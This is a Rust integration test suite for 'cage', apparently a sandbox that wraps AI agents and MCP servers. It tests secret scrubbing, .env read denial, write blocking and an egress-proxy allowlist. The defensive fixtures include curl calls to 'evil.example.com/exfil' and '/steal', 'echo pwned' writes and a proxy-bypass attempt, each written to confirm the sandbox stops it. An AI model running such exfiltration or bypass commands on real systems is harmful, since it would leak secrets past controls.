use std::fs;
use std::io::{Read, Write};
use std::net::TcpListener;
use std::process::Command;
use std::thread;

use tempfile::TempDir;

fn cage_bin() -> Command {
    Command::new(env!("CARGO_BIN_EXE_cage"))
}

#[test]
fn dry_run_writes_only_to_stderr_and_never_leaks_secret_values() {
    let tmp = TempDir::new().unwrap();
    fs::write(tmp.path().join(".env"), "DB_PASS=topsecret").unwrap();

    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .env("AWS_SECRET_ACCESS_KEY", "SUPER_SECRET_AWS_VAL_999")
        .env("GITHUB_TOKEN", "ghp_SUPER_SECRET_GH_999")
        .args([
            "--preset",
            "claude",
            "--dry-run",
            "--",
            "claude",
            "--version",
        ])
        .output()
        .expect("failed to execute cage");

    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(
        out.stdout.is_empty(),
        "dry-run must NEVER write to stdout, got: {}",
        String::from_utf8_lossy(&out.stdout)
    );

    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(stderr.contains("[cage: POLICY] dry-run"));
    assert!(stderr.contains("api.anthropic.com"));
    assert!(stderr.contains(".env*: denied"));
    assert!(stderr.contains("AWS_SECRET_ACCESS_KEY"));
    assert!(stderr.contains("GITHUB_TOKEN"));
    // Secret VALUES must never appear in dry-run output.
    assert!(!stderr.contains("SUPER_SECRET_AWS_VAL_999"));
    assert!(!stderr.contains("ghp_SUPER_SECRET_GH_999"));
}

#[test]
fn init_generates_parseable_config_and_guards_overwrite() {
    let tmp = TempDir::new().unwrap();

    let first = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .arg("init")
        .output()
        .unwrap();
    assert!(first.status.success());
    let cfg = tmp.path().join("cage.toml");
    assert!(cfg.is_file());

    // Generated cage.toml must parse cleanly with `--config`.
    let dry = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args(["--config", "cage.toml", "--dry-run", "--", "node", "-v"])
        .output()
        .unwrap();
    assert!(
        dry.status.success(),
        "generated cage.toml failed to parse: {}",
        String::from_utf8_lossy(&dry.stderr)
    );
    assert!(String::from_utf8_lossy(&dry.stderr).contains("preset:  mcp-stdio"));

    // Second init without --force must fail cleanly.
    let second = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .arg("init")
        .output()
        .unwrap();
    assert!(!second.status.success());
    assert!(String::from_utf8_lossy(&second.stderr).contains("[cage: BLOCKED]"));

    // Init with --force succeeds.
    let forced = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args(["init", "--force"])
        .output()
        .unwrap();
    assert!(forced.status.success());
}

#[test]
fn doctor_runs_and_reports_capabilities() {
    let out = cage_bin()
        .env("NO_COLOR", "1")
        .arg("doctor")
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "doctor failed: stdout={} stderr={}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("[cage doctor]"));
    assert!(stdout.contains("Environment scrubbing"));
}

#[test]
fn missing_command_exits_with_code_2() {
    let out = cage_bin().env("NO_COLOR", "1").output().unwrap();
    assert_eq!(out.status.code(), Some(2));
    assert!(String::from_utf8_lossy(&out.stderr).contains("[cage: BLOCKED]"));
}

#[test]
fn rejects_explicit_grant_inside_denied_path() {
    let tmp = TempDir::new().unwrap();
    let secret_dir = tmp.path().join("secrets");
    fs::create_dir_all(&secret_dir).unwrap();

    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--read",
            "./secrets",
            "--deny",
            "./secrets",
            "--dry-run",
            "--",
            "echo",
            "hi",
        ])
        .output()
        .unwrap();

    assert!(out.status.success());
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(stderr.contains("[cage: BLOCKED] refused filesystem grant"));
}

#[test]
fn audit_keeps_jsonrpc_stdout_pristine_and_scrubs_secrets_live() {
    let tmp = TempDir::new().unwrap();

    #[cfg(target_os = "windows")]
    let child_cmd = [
        "cmd",
        "/c",
        "echo jsonrpc=2.0 aws=%AWS_SECRET_ACCESS_KEY% ant=%ANTHROPIC_API_KEY%",
    ];
    #[cfg(not(target_os = "windows"))]
    let child_cmd = [
        "sh",
        "-c",
        r#"printf 'jsonrpc=2.0 aws=%s ant=%s\n' "$AWS_SECRET_ACCESS_KEY" "$ANTHROPIC_API_KEY""#,
    ];

    let mut args = vec![
        "--preset",
        "mcp-stdio",
        "--audit",
        "--pass-env",
        "ANTHROPIC_API_KEY",
        "--",
    ];
    args.extend_from_slice(&child_cmd);

    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .env("AWS_SECRET_ACCESS_KEY", "aws-leaked-secret")
        .env("ANTHROPIC_API_KEY", "ant-allowed-key")
        .args(&args)
        .output()
        .unwrap();

    assert!(
        out.status.success(),
        "child failed: stderr={}",
        String::from_utf8_lossy(&out.stderr)
    );

    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);

    // Stdout must contain ONLY the child's stream — never `[cage: AUDIT]`.
    assert!(!stdout.contains("[cage:"));
    assert!(
        stdout.contains("jsonrpc=2.0"),
        "unexpected stdout: {stdout}"
    );
    assert!(!stdout.contains("aws-leaked-secret"));
    assert!(
        stdout.contains("ant-allowed-key"),
        "unexpected stdout: {stdout}"
    );

    // Audit metadata goes strictly to stderr.
    assert!(stderr.contains("[cage: AUDIT]"));
}

#[cfg(target_os = "windows")]
#[test]
fn windows_strict_low_integrity_blocks_file_writes() {
    let tmp = TempDir::new().unwrap();
    let target = tmp.path().join("blocked_by_low_il.txt");

    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--preset",
            "strict",
            "--",
            "cmd",
            "/c",
            "echo pwned > blocked_by_low_il.txt",
        ])
        .output()
        .unwrap();

    assert!(
        !out.status.success(),
        "expected write under Low Integrity strict preset to fail"
    );
    assert!(
        !target.exists(),
        "Low Integrity Level must block writes to Medium-integrity directories"
    );
}

#[cfg(any(target_os = "linux", target_os = "macos"))]
#[test]
fn unix_sandbox_blocks_writes_and_dotenv_reads_under_strict_preset() {
    let tmp = TempDir::new().unwrap();
    fs::write(tmp.path().join(".env"), "TOP_SECRET_DOTENV=42").unwrap();
    fs::write(tmp.path().join("public.txt"), "hello-public").unwrap();
    let blocked_write = tmp.path().join("should_not_exist.txt");

    // Allowed read succeeds.
    let ok_read = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args(["--preset", "strict", "--", "cat", "public.txt"])
        .output()
        .unwrap();
    assert!(
        ok_read.status.success(),
        "expected read of public.txt to succeed: stderr={}",
        String::from_utf8_lossy(&ok_read.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&ok_read.stdout), "hello-public");

    // Reading .env is blocked by kernel sandbox (Landlock decomposition / Seatbelt regex).
    let env_read = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args(["--preset", "strict", "--", "cat", ".env"])
        .output()
        .unwrap();
    assert!(
        !env_read.status.success(),
        "expected kernel sandbox to deny reading .env"
    );
    assert!(!String::from_utf8_lossy(&env_read.stdout).contains("TOP_SECRET_DOTENV"));

    // Writing to read-only workspace is blocked by kernel sandbox.
    let write_attempt = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--preset",
            "strict",
            "--",
            "sh",
            "-c",
            "echo pwned > should_not_exist.txt",
        ])
        .output()
        .unwrap();
    assert!(
        !write_attempt.status.success(),
        "expected kernel sandbox to deny write in strict read-only preset"
    );
    assert!(!blocked_write.exists());
}

#[test]
fn egress_proxy_allows_allowlisted_host_and_blocks_exfiltration_live() {
    let tmp = TempDir::new().unwrap();

    let upstream = TcpListener::bind("127.0.0.1:0").unwrap();
    let mock_port = upstream.local_addr().unwrap().port();
    let server = thread::spawn(move || {
        if let Ok((mut stream, _)) = upstream.accept() {
            let mut buf = [0u8; 1024];
            let _ = stream.read(&mut buf);
            let _ = stream.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 11\r\nConnection: close\r\n\r\nCAGE_OK_200",
            );
        }
    });

    let allow_spec = format!("127.0.0.1:{mock_port}");
    let allow_url = format!("http://127.0.0.1:{mock_port}/health");
    let curl_bin = if cfg!(target_os = "windows") {
        "curl.exe"
    } else {
        "curl"
    };

    // 1. Allowlisted host traverses cage's in-process egress proxy cleanly.
    let ok_out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--net",
            &allow_spec,
            "--audit",
            "--",
            curl_bin,
            "-sS",
            "--max-time",
            "5",
            &allow_url,
        ])
        .output()
        .expect("failed to execute cage + curl");

    assert!(
        ok_out.status.success(),
        "allowlisted request failed: stdout={} stderr={}",
        String::from_utf8_lossy(&ok_out.stdout),
        String::from_utf8_lossy(&ok_out.stderr)
    );
    assert_eq!(String::from_utf8_lossy(&ok_out.stdout), "CAGE_OK_200");
    let ok_stderr = String::from_utf8_lossy(&ok_out.stderr);
    assert!(
        ok_stderr.contains("egress_allowed=1"),
        "stderr: {ok_stderr}"
    );
    assert!(
        ok_stderr.contains("egress_blocked=0"),
        "stderr: {ok_stderr}"
    );

    let _ = server.join();

    // 2. Disallowed host is blocked by proxy with 403 Forbidden + real-time stderr alert.
    let blocked_out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--net",
            &allow_spec,
            "--audit",
            "--",
            curl_bin,
            "-sS",
            "-i",
            "--max-time",
            "5",
            "http://evil.example.com/exfil",
        ])
        .output()
        .expect("failed to execute cage + curl for blocked host");

    let blocked_stdout = String::from_utf8_lossy(&blocked_out.stdout);
    let blocked_stderr = String::from_utf8_lossy(&blocked_out.stderr);
    assert!(
        blocked_stdout.contains("403 Forbidden"),
        "expected 403 Forbidden on stdout, got: stdout={blocked_stdout} stderr={blocked_stderr}"
    );
    assert!(blocked_stdout.contains("X-Cage-Blocked: egress-denied"));
    assert!(
        blocked_stderr.contains("[cage: BLOCKED] network egress denied: evil.example.com:80"),
        "expected real-time BLOCKED alert on stderr, got: {blocked_stderr}"
    );
    assert!(
        blocked_stderr.contains("egress_blocked=1"),
        "stderr: {blocked_stderr}"
    );
}

#[cfg(target_os = "macos")]
#[test]
fn macos_seatbelt_blocks_direct_proxy_bypass() {
    let tmp = TempDir::new().unwrap();
    let upstream = TcpListener::bind("127.0.0.1:0").unwrap();
    let mock_port = upstream.local_addr().unwrap().port();
    let allow_spec = format!("127.0.0.1:{mock_port}");
    let bypass_url = format!("http://127.0.0.1:{mock_port}/bypass");

    // Attempting to bypass HTTP_PROXY directly must be rejected by Seatbelt's
    // port-pinned `(allow network-outbound (remote tcp "localhost:<proxy_port>"))`.
    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .args([
            "--net",
            &allow_spec,
            "--",
            "curl",
            "-sS",
            "--max-time",
            "3",
            "--noproxy",
            "*",
            &bypass_url,
        ])
        .output()
        .unwrap();

    assert!(
        !out.status.success(),
        "expected Seatbelt kernel proxy-pinning to block direct --noproxy connection"
    );
}

#[test]
fn audit_log_writes_tamper_protected_jsonl_without_leaking_secrets() {
    let tmp = TempDir::new().unwrap();
    let log_file = tmp.path().join("audit.jsonl");

    let curl_bin = if cfg!(target_os = "windows") {
        "curl.exe"
    } else {
        "curl"
    };

    let out = cage_bin()
        .current_dir(tmp.path())
        .env("NO_COLOR", "1")
        .env("AWS_SECRET_ACCESS_KEY", "SUPER_SECRET_NEVER_LOG")
        .args([
            "--net",
            "api.anthropic.com",
            "--audit-log",
            log_file.to_str().unwrap(),
            "--",
            curl_bin,
            "-sS",
            "--max-time",
            "5",
            "http://evil.example.com/steal",
        ])
        .output()
        .expect("failed to run cage with --audit-log");

    assert!(log_file.is_file(), "expected audit log file to be created");
    let content = fs::read_to_string(&log_file).unwrap();
    let lines: Vec<&str> = content.lines().collect();
    assert!(
        lines.len() >= 3,
        "expected run_start, egress_blocked, run_end lines; got: {content} (stderr={})",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(lines[0].contains("\"event\":\"run_start\""));
    assert!(lines[0].contains("AWS_SECRET_ACCESS_KEY"));
    assert!(!content.contains("SUPER_SECRET_NEVER_LOG"));
    assert!(content.contains("\"event\":\"egress_blocked\""));
    assert!(content.contains("\"host\":\"evil.example.com\""));
    assert!(lines.last().unwrap().contains("\"event\":\"run_end\""));
    assert!(lines.last().unwrap().contains("\"egress_blocked\":1"));
}
